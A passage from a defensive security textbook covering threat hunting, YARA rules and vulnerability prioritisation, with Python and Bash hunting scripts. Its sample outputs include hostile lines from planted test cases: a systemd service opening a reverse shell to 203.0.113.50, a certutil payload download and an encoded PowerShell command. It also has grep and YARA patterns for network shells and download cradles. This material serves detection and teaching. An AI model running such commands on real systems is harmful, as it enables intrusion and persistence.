Detection rules catch what you already know to look for. **Threat hunting** is the proactive search for attackers who have slipped past them. A hunter starts from a hypothesis ("an attacker could be persisting through scheduled tasks we do not alert on"), searches the data, and either finds something or comes away with better knowledge of normal and often a new detection rule. This chapter covers how to plan hunts, the core analysis techniques, three worked hunts and how threat intelligence feeds the whole process.

### 8.1 What hunting is and is not

Hunting is not staring at dashboards or re-running the same searches every day; that is monitoring. It is not triaging alerts either. A hunt is a time-boxed investigation driven by a question that existing detections do not answer. Every hunt should end with one of three outcomes:

- **Found something**: escalate to incident response (Chapter 12).
- **Found nothing, learned something**: document what normal looks like and which data was missing.
- **Built something**: a new detection, a dashboard, a hardening recommendation or a data collection fix.

The third outcome is where most of the long-term value lies. A mature program measures hunting by the detections and improvements it produces, not by the number of hunts run.

### 8.2 Kinds of hypothesis

| Type | Starting point | Example |
| --- | --- | --- |
| Intelligence-driven | A report about a threat group or campaign | "Group X uses `certutil` to download tools. Has that happened here?" |
| TTP-driven | An ATT&CK technique you have weak coverage for | "Attackers may persist through new scheduled tasks named like legitimate software." |
| Anomaly or baseline | Statistical outliers in your own data | "Which processes run on only one or two of our 3,000 workstations?" |
| Situational | A change in your environment or risk | "We just acquired a company. Are any of its hosts beaconing out?" |

Good hypotheses are specific and testable with data you have. "Look for hackers" is not a hypothesis; "find PowerShell started by Office applications in the last 30 days" is.

### 8.3 A hunting process

Several frameworks describe hunting. **PEAK** (Prepare, Execute, Act with Knowledge), published by Splunk's SURGe team in 2023, is a clear modern one, and the older **TaHiTI** model from Dutch financial institutions is similar. In practice:

1. **Prepare.** Choose the topic, write the hypothesis, map it to ATT&CK, identify the data sources and check they exist and are complete for the period. Set a time box (often one to five days).
2. **Execute.** Search, stack, filter and pivot. Start broad, then narrow. Keep notes as you go: queries, what you excluded and why, and what you found.
3. **Act.** Escalate findings. Write up the hunt. Turn repeatable logic into detections, and fix any data gaps you found.

Store hunt write-ups somewhere searchable, so the next hunter on a similar topic starts from your notes rather than from zero.

### 8.4 Core techniques

- **Searching** for specific known patterns: a command line, a file name, a domain.
- **Stacking** (also called frequency analysis or long-tail analysis): count how often each value occurs across many systems and examine the rarest. On 3,000 workstations, a program that runs on 2,995 of them is almost certainly fine; one that runs on 2 deserves a look.
- **Grouping and clustering**: put events together by shared features (same parent process, same hash, same destination, same hour) to see campaigns rather than single events.
- **Baselining and outliers**: compare an entity with its own history or its peers. A finance clerk downloading ten times their normal volume, or a server talking to a country it never has before.
- **Visualising**: timelines, process trees and graphs of logins between machines make patterns obvious that tables hide.

### 8.5 Worked example: stacking process creation

**Hypothesis:** malware or attacker tools on our workstations will appear as rare parent and child process combinations, or as programs running from user-writable folders.

**Data:** a week of process-creation events (Sysmon event 1 or EDR process events) from 60 workstations, exported with host, user, parent image, image and command line. This sample set was generated for the book and contains normal activity plus a few planted findings.

```python
#!/usr/bin/env python3
"""stack_processes.py: 'stack' process-creation events to find the rare and the odd.

Stacking means counting how often each value occurs across many hosts. Attacker
activity is usually rare, so the bottom of the stack is where to look first.
Input: JSON lines with host, user, parent, image and command_line fields
(for example exported from Sysmon event 1 or EDR process events).
"""
import json
import re
import sys
from collections import defaultdict

USER_WRITABLE = re.compile(r"\\(Users\\Public|AppData\\Local\\Temp|Downloads|ProgramData)\\", re.I)
LOLBINS = {"certutil.exe", "mshta.exe", "regsvr32.exe", "rundll32.exe", "bitsadmin.exe",
           "wmic.exe", "schtasks.exe", "msbuild.exe", "installutil.exe"}


def basename(path):
    return path.rsplit("\\", 1)[-1].lower()


def main(path, max_hosts=2):
    pairs = defaultdict(set)              # (parent exe, child exe) -> hosts where seen
    examples = {}
    with open(path) as f:
        events = [json.loads(line) for line in f]
    for e in events:
        key = (basename(e["parent"]), basename(e["image"]))
        pairs[key].add(e["host"])
        examples.setdefault(key, e)

    total_hosts = len({e["host"] for e in events})
    print(f"{len(events)} events from {total_hosts} hosts, {len(pairs)} distinct parent->child pairs\n")
    print(f"Rare parent->child pairs (seen on <= {max_hosts} hosts):")
    for key, hosts in sorted(pairs.items(), key=lambda kv: len(kv[1])):
        if len(hosts) > max_hosts:
            break
        ex = examples[key]
        print(f"  {len(hosts)} host(s)  {key[0]} -> {key[1]:<16} {sorted(hosts)}  {ex['command_line'][:70]}")

    print("\nExecutables started from user-writable folders:")
    for e in events:
        if USER_WRITABLE.search(e["image"]):
            print(f"  {e['host']}  {e['image']}")

    print("\nLiving-off-the-land binaries (review each):")
    for e in events:
        if basename(e["image"]) in LOLBINS:
            print(f"  {e['host']}  {e['command_line'][:90]}")


if __name__ == "__main__":
    main(sys.argv[1])
```

```text
$ python3 stack_processes.py process_events.jsonl
3295 events from 60 hosts, 14 distinct parent->child pairs

Rare parent->child pairs (seen on <= 2 hosts):
  1 host(s)  powershell.exe -> svchost.exe      ['WS017']  C:\Users\Public\svchost.exe
  1 host(s)  explorer.exe -> setuphelper.exe  ['WS033']  SetupHelper.exe
  1 host(s)  svchost.exe -> schtasks.exe     ['WS017']  schtasks /create /tn "OneDrive Update" /tr C:\Users\Public\svchost.exe
  1 host(s)  winword.exe -> powershell.exe   ['WS017']  powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ
  1 host(s)  cmd.exe -> certutil.exe     ['WS042']  certutil -urlcache -split -f http://203.0.113.50/tool.exe C:\Users\use

Executables started from user-writable folders:
  WS017  C:\Users\Public\svchost.exe
  WS033  C:\Users\user033\Downloads\SetupHelper.exe

Living-off-the-land binaries (review each):
  WS017  schtasks /create /tn "OneDrive Update" /tr C:\Users\Public\svchost.exe /sc minute /mo 30
  WS042  certutil -urlcache -split -f http://203.0.113.50/tool.exe C:\Users\user042\AppData\Local\T
```

Out of 3,295 events, the stack reduces the review to a handful of lines. Working through them:

- **WS017 is compromised.** Word started an encoded PowerShell command (a malicious macro), PowerShell started a program called `svchost.exe` from `C:\Users\Public` (the real `svchost.exe` lives only in `System32`), and that program created a scheduled task named "OneDrive Update" that runs it every 30 minutes. That is initial access, execution, masquerading and persistence in three events. Escalate to incident response.
- **WS042** used `certutil`, a Windows certificate tool, to download an executable from the same IP address seen in Chapter 7's network alerts. Attackers abuse `certutil` this way often enough that it has its own ATT&CK entry. Escalate.
- **WS033** ran `SetupHelper.exe` from the Downloads folder. This may be a user installing software. Check the file's hash and signature, ask the user, and check whether software installs are allowed.

Notice one subtlety. The pair `svchost.exe -> schtasks.exe` looks harmless by name, because the script compared only file names. The parent was really the fake `svchost.exe` in `C:\Users\Public`. Stack on full paths as well as names, and treat any system binary name running from the wrong folder as suspicious (ATT&CK calls this *Masquerading*, T1036).

**Act:** the WS017 sequence becomes three detections: Office spawning PowerShell (already written in Chapter 6), system binary names outside system folders, and scheduled tasks created by programs in user-writable paths.

### 8.6 Worked example: hunting for Linux persistence

**Hypothesis:** an attacker who compromised a Linux server will have set up a way back in: a cron job, a systemd service, an SSH key or a preload library.

The script below lists the usual persistence locations and highlights recent changes and suspicious content. It is read-only:

```bash
#!/usr/bin/env bash
# linux_persistence_hunt.sh: list common Linux persistence locations for review.
# Read-only. Run as root. Review everything modified recently or pointing at odd paths.
DAYS=${1:-30}

section() { printf '\n== %s\n' "$1"; }

section "Cron entries (system and users)"
grep -HvE '^\s*(#|$)' /etc/crontab /etc/cron.d/* /var/spool/cron/crontabs/* 2>/dev/null

section "Files in cron and systemd directories changed in the last $DAYS days"
find /etc/cron* /etc/systemd/system /usr/lib/systemd/system /lib/systemd/system \
     -type f -mtime -"$DAYS" -printf '%TY-%Tm-%Td %TH:%TM  %p\n' 2>/dev/null | sort

section "systemd services that run shells, network tools or files from temp folders"
grep -lE 'ExecStart=.*(/tmp/|/dev/shm/|/var/tmp/|bash -i|/dev/tcp|[ /]nc |curl |wget )' \
     /etc/systemd/system/*.service /usr/lib/systemd/system/*.service 2>/dev/null |
     while read -r f; do echo "$f: $(grep -m1 '^ExecStart=' "$f")"; done

section "SSH authorized_keys files"
for f in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
    [ -f "$f" ] && { echo "$f ($(wc -l < "$f") keys, modified $(date -r "$f" '+%F %T'))";
                     awk '{print "   ", $1, $NF}' "$f"; }
done

section "Dynamic linker preloads (should normally be empty)"
[ -s /etc/ld.so.preload ] && cat /etc/ld.so.preload || echo "(none)"
env | grep -E '^LD_PRELOAD=' || true

section "Executable files in temp folders"
find /tmp /var/tmp /dev/shm -type f -perm -u+x -printf '%TY-%Tm-%Td %TH:%TM  %p\n' 2>/dev/null

section "Shell start-up files changed in the last $DAYS days"
find /etc/profile /etc/profile.d /etc/bash.bashrc /root/.bashrc /home/*/.bashrc /home/*/.profile \
     -type f -mtime -"$DAYS" 2>/dev/null
```

To test it, we planted three common persistence mechanisms on the test machine (a cron job running a hidden script from `/tmp`, a systemd service with a reverse shell, and an extra root SSH key) and ran the hunt for changes in the last day. The output is below. Two entries that belonged to the test environment's own tooling are marked as removed, and the normal system cron jobs are left out:

```text

== Cron entries (system and users)
/etc/cron.d/apt-update-check:*/15 * * * * root /tmp/.x/upd.sh >/dev/null 2>&1

== Files in cron and systemd directories changed in the last 1 days
2026-12-23 02:37  /etc/cron.d/apt-update-check
2026-12-23 02:37  /etc/systemd/system/dbus-helper.service

== systemd services that run shells, network tools or files from temp folders
/etc/systemd/system/dbus-helper.service: ExecStart=/bin/bash -c "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"

== SSH authorized_keys files
/root/.ssh/authorized_keys (1 keys, modified 2026-12-23 02:37:50)
    ssh-ed25519 backup@unknown

== Dynamic linker preloads (should normally be empty)
[one entry belonging to the test environment removed]

== Executable files in temp folders
2026-12-23 02:37  /tmp/.x/upd.sh

== Shell start-up files changed in the last 1 days
[one entry belonging to the test environment removed]
```

Every planted item stands out: the cron file named to look like an apt job but running `/tmp/.x/upd.sh` (a hidden folder in a temp directory), a "D-Bus helper" service that opens an interactive shell to an external address, and a root SSH key with an unfamiliar comment, all modified within minutes of each other. The legitimate cron entries for `e2scrub` and PHP session cleanup also appeared in the first section (omitted above); in a real hunt you would compare against a known-good baseline of the same server build.

The first version of this script also flagged `chrony-wait.service`, because the pattern `nc ` matched the end of the word `waitsync `. Tightening the pattern to `[ /]nc ` removed that false positive. Testing your hunting tools against both good and bad examples matters as much as testing detection rules.

### 8.7 YARA: hunting by content

**YARA** describes files by their content: strings, byte patterns and conditions. It is the standard way to share and hunt for malware, web shells and attacker tools. A rule has `meta` (description), `strings` (text, hex or regular expressions) and a `condition` that combines them.

These two rules hunt for PHP web shells that evaluate encoded data from HTTP requests, and for PowerShell "download cradles" that fetch and run code from the web:

```text
rule PHP_Webshell_Eval_Request
{
    meta:
        description = "PHP file that evaluates decoded data taken from an HTTP request"
        author = "Defensive Security and Incident Response (book example)"
        date = "2026-12-23"
        reference = "https://attack.mitre.org/techniques/T1505/003/"
    strings:
        $php = "<?php" nocase
        $exec1 = /\beval\s*\(/ nocase
        $exec2 = /\bassert\s*\(/ nocase
        $exec3 = /"as"\s*\.\s*"sert"/ nocase          // string-splitting trick
        $dec1 = "base64_decode" nocase
        $dec2 = "gzinflate" nocase
        $dec3 = "str_rot13" nocase
        $in1 = "$_POST" nocase
        $in2 = "$_REQUEST" nocase
        $in3 = "$_COOKIE" nocase
    condition:
        $php at 0 and filesize < 200KB and
        1 of ($exec*) and 1 of ($dec*) and 1 of ($in*)
}

rule PowerShell_Download_Cradle
{
    meta:
        description = "PowerShell that downloads a string from the web and executes it"
        author = "Defensive Security and Incident Response (book example)"
        date = "2026-12-23"
        reference = "https://attack.mitre.org/techniques/T1059/001/"
    strings:
        $dl1 = "DownloadString" nocase
        $dl2 = "DownloadData" nocase
        $dl3 = "Invoke-WebRequest" nocase
        $dl4 = "Net.WebClient" nocase
        $ex1 = "IEX" nocase fullword
        $ex2 = "Invoke-Expression" nocase
    condition:
        filesize < 500KB and 1 of ($dl*) and 1 of ($ex*)
}
```

Notice the defensive choices. The web shell rule requires three separate signals (an execution function, a decoding function and request input) rather than one, which keeps false positives low. It also includes the string-splitting trick `"as"."sert"` that attackers use to hide `assert` from simple searches. Conditions like `filesize < 200KB` and `$php at 0` make the rule fast and precise.

A small scanner applies the rules to a directory tree and records a hash for each match, so you can search for the same file elsewhere:

```python
#!/usr/bin/env python3
"""yara_scan.py: scan a directory tree with YARA rules and print matches with SHA-256.

Usage: python3 yara_scan.py hunting.yar /var/www
"""
import hashlib
import os
import sys

import yara


def sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(65536), b""):
            h.update(block)
    return h.hexdigest()


def main(rule_file, root):
    rules = yara.compile(filepath=rule_file)
    scanned = hits = 0
    for dirpath, _dirs, files in os.walk(root):
        for name in files:
            path = os.path.join(dirpath, name)
            scanned += 1
            try:
                matches = rules.match(path, timeout=30)
            except yara.Error as err:
                print(f"ERROR {path}: {err}")
                continue
            for m in matches:
                hits += 1
                print(f"MATCH {m.rule:<28} {path}  sha256={sha256(path)[:16]}...")
    print(f"\n{scanned} files scanned, {hits} match(es)")


if __name__ == "__main__":
    main(sys.argv[1], sys.argv[2])
```

We scanned a sample web root and scripts folder containing two malicious PHP files, one normal PHP file, one malicious PowerShell script and one normal backup script:

```text
$ python3 yara_scan.py hunting.yar samples
MATCH PowerShell_Download_Cradle   samples/scripts/update.ps1  sha256=c1741a5cb489bd93...
MATCH PHP_Webshell_Eval_Request    samples/www/cache.php  sha256=e5ecfb6a74e2c9ce...
MATCH PHP_Webshell_Eval_Request    samples/www/img.php  sha256=caa07789465b5f7a...

5 files scanned, 3 match(es)
```

Both web shells were found, including `img.php`, which hides `assert` and layers three encodings, and the normal `index.php` and `backup.ps1` were not flagged. Community rule collections (for example the YARA rules published by security vendors and researchers, and the YARA-Forge packages) give you thousands more; test any community rule on a sample of your own clean files before using it at scale, because a rule that flags half your web root wastes a day.

### 8.8 Threat intelligence

**Threat intelligence** is information about threats that helps you make decisions. It comes at three levels:

| Level | Audience | Example | Use |
| --- | --- | --- | --- |
| Strategic | Leaders | "Ransomware groups are targeting manufacturers in our region through VPN vulnerabilities" | Budget and priorities |
| Operational | Security managers, hunters | "Group X gets in through phishing with ISO attachments, then uses AnyDesk for persistence" | Hunts, detection priorities |
| Tactical | Analysts, tools | IP addresses, domains, file hashes, YARA and Sigma rules | Blocking, matching, enrichment |

Sources include government agencies (national CERTs and cyber centres publish advisories with indicators and detection guidance), industry sharing groups (ISACs), vendors, open-source feeds and your own incidents, which are the most relevant intelligence you will ever have.

Intelligence is shared in standard formats: **STIX** describes threats (indicators, malware, campaigns, relationships) in JSON, and **TAXII** is the protocol for exchanging STIX. **MISP** is a widely used open-source platform for storing and sharing intelligence, and **OpenCTI** is another. Feed tactical indicators into your SIEM and firewalls automatically, with an expiry date, because IP addresses and domains change hands and old indicators cause false positives.

Use intelligence actively: read each relevant advisory, ask whether the described techniques would work in your environment and whether you would see them, and turn the answers into hunts, detections and hardening tasks. That loop, from intelligence to hunt to detection, is the heart of a threat-informed defense.

### Key points

- Hunting is a time-boxed, hypothesis-driven search for what detections miss; measure it by the detections and fixes it produces.
- Write specific, testable hypotheses from intelligence, ATT&CK gaps, anomalies or changes in your environment.
- Stacking, grouping, baselining and visualising are the core techniques. Attackers are usually rare.
- Stack on full paths, not just names, to catch masquerading.
- Test hunting tools and YARA rules against known-good files as well as known-bad ones.
- Use strategic, operational and tactical intelligence for different decisions, and expire tactical indicators.

### Exercises

1. **(E)** Rewrite "look for malware" as two specific, testable hunting hypotheses.
2. **(E)** Why might a program that runs on 2 of 3,000 workstations deserve more attention than one that runs on 2,995?
3. **(M)** Modify `stack_processes.py` to stack on the full image path as well as the file name, and to flag any file named like a Windows system binary (`svchost.exe`, `lsass.exe`, `csrss.exe`, `services.exe`) running outside `C:\Windows\System32`. Show that it now flags the fake `svchost.exe` directly.
4. **(M)** Add a check to `linux_persistence_hunt.sh` for new or changed files in `/etc/sudoers.d/` and for user accounts with UID 0 other than root.
5. **(M)** Write a YARA rule that detects a JSP web shell which takes a command from a request parameter and passes it to `Runtime.getRuntime().exec`. Create one positive and one negative sample and test it.
6. **(H)** Pick a recent government advisory about a threat group. Extract three of its techniques, write a hunting hypothesis for each, list the data you would need, and say whether your environment (or lab) currently has that data.


## Chapter 9. Vulnerability Management

Every organisation has more vulnerabilities than it can fix. A typical scan of a few hundred systems reports thousands of findings, most rated "high" or "critical". Patching them in scanner order wastes effort on issues no attacker will use, while the handful that criminals are exploiting today waits in the queue. Good vulnerability management is about choosing well: knowing what you have, finding what is wrong, fixing what matters most first, and proving it is fixed.

### 9.1 The lifecycle

1. **Discover assets.** You cannot scan what you do not know exists. Combine your CMDB, cloud inventories, endpoint agent lists, network scans and DHCP and DNS records, and reconcile them regularly.
2. **Assess.** Find vulnerabilities with scanners, agents, software inventories and vendor advisories.
3. **Prioritise** using exploitation evidence, exposure and asset value, not severity alone.
4. **Remediate**: patch, upgrade, change configuration, or apply a compensating control.
5. **Verify** that the fix worked by rescanning.
6. **Report** on progress against service-level targets, and feed lessons back into the process.

The cycle never ends. New vulnerabilities are published every day: over 40,000 CVE records were published in 2024, more than in any earlier year.

### 9.2 Finding vulnerabilities

| Method | What it sees | Strength | Limitation |
| --- | --- | --- | --- |
| Unauthenticated network scan | Open ports, service banners, remotely detectable flaws | Attacker's view; finds unknown hosts | Misses most local software issues; guesses from banners |
| Authenticated (credentialed) scan | Installed packages, versions, configuration | Accurate and complete | Needs credentials managed securely |
| Endpoint agent | Same as authenticated, continuously, including laptops off the network | Covers remote and roaming devices | Agent must be deployed everywhere |
| External attack surface monitoring | Your internet-facing assets as the internet sees them | Finds forgotten servers and shadow IT | Only the outside view |
| Software composition analysis and container scanning | Vulnerable libraries in code and images (Chapter 10) | Catches issues before deployment | Reports many unreachable findings |
| Cloud posture management | Misconfigurations in cloud accounts (Chapter 11) | Configuration, not just software | Needs tuning |

Use several. Internet-facing systems deserve continuous external monitoring, because attackers scan the whole IPv4 internet within hours of a new exploit being published.

### 9.3 Measuring severity: CVSS

The **Common Vulnerability Scoring System** (CVSS), maintained by FIRST, scores how severe a vulnerability is from 0 to 10. Version 4.0, released in November 2023, has four metric groups:

- **Base**: the intrinsic characteristics (attack vector, complexity, privileges and user interaction needed, impact on the vulnerable and subsequent systems).
- **Threat**: whether exploitation is attacked, has proof-of-concept code, or is unreported.
- **Environmental**: your own context, such as how important confidentiality is for this system and what controls are in place.
- **Supplemental**: extra information such as whether exploitation is automatable, which does not change the score.

CVSS 4.0 names scores by the groups used: CVSS-B is base only, CVSS-BT adds threat, CVSS-BE adds environmental and CVSS-BTE uses all three. Severity bands are None (0), Low (0.1 to 3.9), Medium (4.0 to 6.9), High (7.0 to 8.9) and Critical (9.0 to 10.0). Many tools still report CVSS 3.1, which works similarly but lacks the threat group.

The trap is that almost everyone uses only the base score, which measures how bad a vulnerability *could* be, not how likely it is to be used against you. Most published vulnerabilities are never exploited in the wild.

### 9.4 Measuring likelihood: EPSS and KEV

Two free data sources answer the more useful question, "is anyone exploiting this?"

- The **Exploit Prediction Scoring System** (EPSS), also from FIRST, gives each CVE a daily probability (0 to 1) that exploitation activity will be observed in the next 30 days, using a model trained on real exploitation data. Version 4 was released in March 2025. Most CVEs score well under 0.01; a small minority score above 0.5.
- The **Known Exploited Vulnerabilities** (KEV) catalog, maintained by the US Cybersecurity and Infrastructure Security Agency (CISA), lists vulnerabilities with reliable evidence of active exploitation. US federal agencies must fix KEV entries by set deadlines under Binding Operational Directive 22-01, and many other organisations use the catalog as their "fix now" list. It is a small fraction of all CVEs, which is exactly why it is useful.

Other countries' agencies publish similar advisories, and vendors flag "exploited in the wild" in their own bulletins. Since 2024 the US National Vulnerability Database has had a large backlog in adding analysis to new CVEs, so do not depend on it alone; vendor advisories, the CVE Program's records and databases such as OSV fill gaps.

**SSVC** (Stakeholder-Specific Vulnerability Categorization), developed by Carnegie Mellon's CERT/CC with CISA, offers a structured alternative to scores: a decision tree over exploitation status, whether exploitation is automatable, technical impact and mission impact, ending in an action (*Track*, *Track\**, *Attend* or *Act*). Its main value is forcing you to write down your decision rules.

### 9.5 Worked example: prioritising a scan

A scan of a mid-sized company returned the ten findings below (the vulnerability IDs and scores are illustrative, not real CVEs). Each finding carries CVSS, EPSS, KEV status, whether the asset is reachable from the internet, and the asset's business criticality from the inventory:

```text
finding_id,asset,vuln_id,title,cvss,epss,kev,internet_facing,asset_criticality
F01,vpn-gw-01,EX-2026-0101,VPN appliance authentication bypass,9.8,0.94,yes,yes,high
F02,hr-laptop-17,EX-2026-0102,Browser use-after-free,8.8,0.21,yes,no,medium
F03,web-01,EX-2026-0103,CMS plugin SQL injection,9.1,0.62,no,yes,high
F04,db-02,EX-2026-0104,Database privilege escalation (local),7.8,0.02,no,no,high
F05,build-03,EX-2026-0105,Compression library heap overflow,9.8,0.004,no,no,medium
F06,print-07,EX-2026-0106,Printer firmware default credentials,7.5,0.11,no,no,low
F07,web-01,EX-2026-0107,Outdated TLS configuration,5.3,0.001,no,yes,high
F08,dc-01,EX-2026-0108,Directory service remote code execution,8.1,0.45,yes,no,critical
F09,kiosk-02,EX-2026-0109,Media player memory corruption,7.8,0.003,no,no,low
F10,mail-01,EX-2026-0110,Mail server SSRF,6.5,0.38,no,yes,high
```

This script applies simple, written-down decision rules, in the spirit of SSVC, and then sorts within each priority by a score that weights exploit likelihood and asset value:

```python
#!/usr/bin/env python3
"""prioritise.py: rank vulnerability findings by real-world risk, not CVSS alone.

Decision rules (a simplified version of the SSVC idea):
  P1 fix within 48 hours: known exploited (KEV), or EPSS >= 0.5 on an internet-facing asset
  P2 fix within 14 days:  EPSS >= 0.1, or internet-facing with CVSS >= 9, or critical asset with CVSS >= 7
  P3 fix within 45 days:  CVSS >= 7
  P4 next patch cycle:    everything else
Within each priority, sort by a score that weights exploit likelihood and asset value.
"""
import csv
import sys

CRITICALITY = {"low": 1, "medium": 2, "high": 3, "critical": 4}
SLA = {"P1": "48 hours", "P2": "14 days", "P3": "45 days", "P4": "next cycle"}


def priority(f):
    cvss, epss = float(f["cvss"]), float(f["epss"])
    kev, exposed = f["kev"] == "yes", f["internet_facing"] == "yes"
    crit = CRITICALITY[f["asset_criticality"]]
    if kev or (epss >= 0.5 and exposed):
        return "P1"
    if epss >= 0.1 or (exposed and cvss >= 9) or (crit >= 4 and cvss >= 7):
        return "P2"
    if cvss >= 7:
        return "P3"
    return "P4"


def score(f):
    exposure = 2 if f["internet_facing"] == "yes" else 1
    return float(f["cvss"]) * (0.5 + float(f["epss"])) * CRITICALITY[f["asset_criticality"]] * exposure


def main(path):
    with open(path, newline="") as fh:
        findings = list(csv.DictReader(fh))
    for f in findings:
        f["priority"], f["score"] = priority(f), score(f)
    findings.sort(key=lambda f: (f["priority"], -f["score"]))

    print(f"{'pri':<4}{'SLA':<11}{'asset':<13}{'cvss':>5}{'epss':>7} {'kev':<4}{'exp':<4}  title")
    for f in findings:
        print(f"{f['priority']:<4}{SLA[f['priority']]:<11}{f['asset']:<13}{f['cvss']:>5}"
              f"{float(f['epss']):>7.3f} {f['kev']:<4}{f['internet_facing']:<4}  {f['title']}")

    by_cvss = sorted(findings, key=lambda f: -float(f["cvss"]))
    print("\nTop 3 by CVSS alone:", ", ".join(f["finding_id"] for f in by_cvss[:3]))
    print("Top 3 by this method:", ", ".join(f["finding_id"] for f in findings[:3]))


if __name__ == "__main__":
    main(sys.argv[1])
```

```text
$ python3 prioritise.py findings.csv
pri SLA        asset         cvss   epss kev exp   title
P1  48 hours   vpn-gw-01      9.8  0.940 yes yes   VPN appliance authentication bypass
P1  48 hours   web-01         9.1  0.620 no  yes   CMS plugin SQL injection
P1  48 hours   dc-01          8.1  0.450 yes no    Directory service remote code execution
P1  48 hours   hr-laptop-17   8.8  0.210 yes no    Browser use-after-free
P2  14 days    mail-01        6.5  0.380 no  yes   Mail server SSRF
P2  14 days    print-07       7.5  0.110 no  no    Printer firmware default credentials
P3  45 days    db-02          7.8  0.020 no  no    Database privilege escalation (local)
P3  45 days    build-03       9.8  0.004 no  no    Compression library heap overflow
P3  45 days    kiosk-02       7.8  0.003 no  no    Media player memory corruption
P4  next cycle web-01         5.3  0.001 no  yes   Outdated TLS configuration

Top 3 by CVSS alone: F01, F05, F03
Top 3 by this method: F01, F03, F08
```

Compare the two top-three lists. Sorting by CVSS alone puts the compression library on a build server (F05, CVSS 9.8) second. It is severe in theory, but EPSS gives it 0.4% likelihood, it is not known to be exploited, and the server is not exposed, so it can wait for the normal cycle. Meanwhile the directory service flaw on a domain controller (F08, CVSS only 8.1) is in the KEV catalog and sits on the most critical asset in the company. CVSS ranking would have left it behind five other items.

The browser flaw on a laptop (F02) also lands in P1 despite a moderate EPSS, because it is known to be exploited. In practice that is usually easy: browsers update themselves, and the task is to confirm they did and restart the ones that have not.

The exact thresholds are yours to choose. What matters is that they are written down, agreed with the business, applied consistently and reviewed when they produce surprising results.

### 9.6 Service levels, exceptions and compensating controls

Agree remediation targets per priority and track them. A common starting point:

| Priority | Typical criteria | Target |
| --- | --- | --- |
| P1 Emergency | Known exploited, or highly likely and internet-facing | 24 to 72 hours |
| P2 High | Likely exploitation, or severe on exposed or critical assets | 7 to 14 days |
| P3 Medium | Severe but unlikely, internal | 30 to 60 days |
| P4 Low | Everything else | Next regular cycle |

Some fixes cannot meet the target: the vendor has no patch yet, the system is an old medical device, or the change window is months away. Handle these through a formal **exception** with an owner, an expiry date and a **compensating control** that reduces the risk in the meantime, such as removing internet exposure, blocking the vulnerable feature, adding a web application firewall rule, isolating the system in its own network zone or adding a specific detection. Review exceptions monthly; they have a way of becoming permanent.

### 9.7 Patching in practice

- **Test, but quickly.** Deploy in rings: a pilot group of IT staff and volunteers, then a broader early group, then everyone. A day or two per ring is usually enough for routine patches.
- **Automate** operating system and browser updates on endpoints; most organisations should have no manual steps there.
- **Know your edge devices.** Firewalls, VPN gateways, load balancers and file-transfer appliances are the most targeted systems on the internet, and often the slowest to patch because they are outside normal tooling. Keep a list, subscribe to their advisories and rehearse an emergency upgrade.
- **Check for compromise as well as patching.** When a widely exploited edge-device vulnerability was public before you patched, assume you may have been hit. Follow the vendor's and government agencies' guidance on indicators of compromise, because patching does not remove a web shell an attacker already planted.
- **Remove what you cannot patch.** End-of-life software receives no fixes. Replace it, or isolate it heavily and record the risk.

### 9.8 Zero-day and emergency process

When a critical vulnerability is under active exploitation and in the news, a predictable rush follows. Have a playbook ready:

1. **Assess exposure** within hours: which assets run the affected product and version, and which are reachable from the internet? A good asset inventory makes this a query instead of a week of emails.
2. **Mitigate** immediately where patches are not yet available: vendor workarounds, disabling the feature, blocking at the edge.
3. **Patch** as soon as fixes are released, starting with exposed systems.
4. **Hunt** for signs of exploitation before the patch date (Chapter 8), using published indicators and detection rules.
5. **Communicate** status to leadership in plain terms: what is affected, what is done, what remains.

### 9.9 Metrics

Report a few metrics that drive action:

- **Coverage**: the share of known assets scanned in the last 30 days. Low coverage makes every other number misleading.
- **Mean time to remediate** per priority.
- **SLA compliance**: the share of findings fixed within target, per priority and per team.
- **Exposure of KEV vulnerabilities**: how many known-exploited vulnerabilities are open, and for how long. This single number tells leadership more than a chart of 20,000 findings.
- **Exceptions**: how many, how old, and how many are past their expiry.

Avoid reporting raw finding counts as success or failure. They rise every time you add a scanner or a new vulnerability class is published, and they reward fixing many trivial issues over a few important ones.

### Key points

- Start with a reconciled asset inventory; scanning coverage underpins everything.
- Use several discovery methods: authenticated scans or agents, external monitoring, code and container scanning, cloud posture checks.
- CVSS measures potential severity; EPSS and KEV measure likelihood and real exploitation. Prioritise with all three plus exposure and asset criticality.
- Write down your decision rules and SLAs, and handle exceptions with owners, expiry dates and compensating controls.
- Patch edge devices first and fastest, and check for compromise when exploitation preceded your patch.
- Report coverage, time to remediate, SLA compliance and open KEV exposure rather than raw counts.

### Exercises

1. **(E)** What is the difference between what CVSS base scores measure and what EPSS measures?
2. **(E)** Why does an accurate asset inventory make the first step of the zero-day playbook fast?
3. **(M)** Add a finding to `findings.csv` for an internet-facing file-transfer server with CVSS 7.2, EPSS 0.71 and not in KEV. Predict its priority before running the script, then check.
4. **(M)** Modify `prioritise.py` to read an `exception_until` date column and print excepted findings separately, with a warning for any exception that has expired.
5. **(M)** A medical imaging device runs an unsupported Windows version and the manufacturer will not allow patches. Write the exception record: risk description, compensating controls (at least three), owner, review date.
6. **(H)** Download the current CISA KEV catalog (JSON) and an EPSS data file from FIRST. Write a script that joins them, then lists the 20 KEV entries with the highest EPSS scores and the vendors that appear most often in KEV over the last 12 months. What does the result suggest about where to focus patching effort?


## Chapter 10. Secure Software Development

Applications are where data lives and where attackers increasingly aim: web application attacks, abused APIs and compromised software supply chains feature in a large share of breaches. Defenders who write or deploy code (and most do, even if it is "just" scripts and infrastructure templates) can prevent whole classes of incident by building security into how software is made. This chapter covers secure development frameworks, threat modelling, the most common coding mistakes and their fixes, automated testing in the pipeline and protecting the software supply chain.

### 10.1 Frameworks

The **NIST Secure Software Development Framework** (SSDF, SP 800-218) groups secure development practices into four areas:

| Group | Aim | Examples |
| --- | --- | --- |
| Prepare the Organization (PO) | People, processes and tools are ready | Security requirements, training, secure toolchains |
| Protect the Software (PS) | Code and releases cannot be tampered with | Access control on repositories, signed releases, archived builds |
| Produce Well-Secured Software (PW) | Software has few vulnerabilities | Threat modelling, secure coding, code review, testing, secure defaults |
| Respond to Vulnerabilities (RV) | Find and fix issues after release | Vulnerability disclosure, root-cause analysis, patches |

